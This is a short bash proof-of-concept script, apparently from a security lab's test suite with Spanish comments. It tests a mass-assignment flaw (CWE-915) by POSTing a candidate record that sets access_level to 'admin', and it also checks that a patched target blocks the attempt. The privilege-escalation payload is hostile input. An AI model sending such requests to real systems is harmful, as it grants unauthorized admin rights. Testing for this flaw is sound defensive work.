#!/usr/bin/env bash
# V05 - Mass assignment (CWE-915). access_level=admin desde el cuerpo.
POC_ID=V05; source "$(dirname "$0")/lib.sh"
RESP="$(curl -s -X POST "$BASE/api/candidates" -H 'Content-Type: application/json' -d '{"name":"Mallory","access_level":"admin"}')"
record "POST /api/candidates {name, access_level:admin}" "$RESP"
LEGIT="$(curl -s -X POST "$BASE/api/candidates" -H 'Content-Type: application/json' -d '{"name":"Ana","summary":"hola"}')"
record "POST /api/candidates legitimo" "$LEGIT"
if [ "$TARGET" = vulnerable ]; then
  echo "$RESP" | grep -q '"access_level":"admin"' && pass "campo privilegiado access_level escrito sin autorizacion (mass assignment; no hay escalada efectiva en el lab)" || fail "no se escribio access_level desde el cuerpo"
else
  echo "$RESP" | grep -q '"access_level":"admin"' && fail "aun se puede asignar access_level"
  echo "$LEGIT" | grep -q '"access_level":"candidate"' && pass "access_level forzado a candidate y registro OK" || fail "el registro legitimo se rompio"
fi
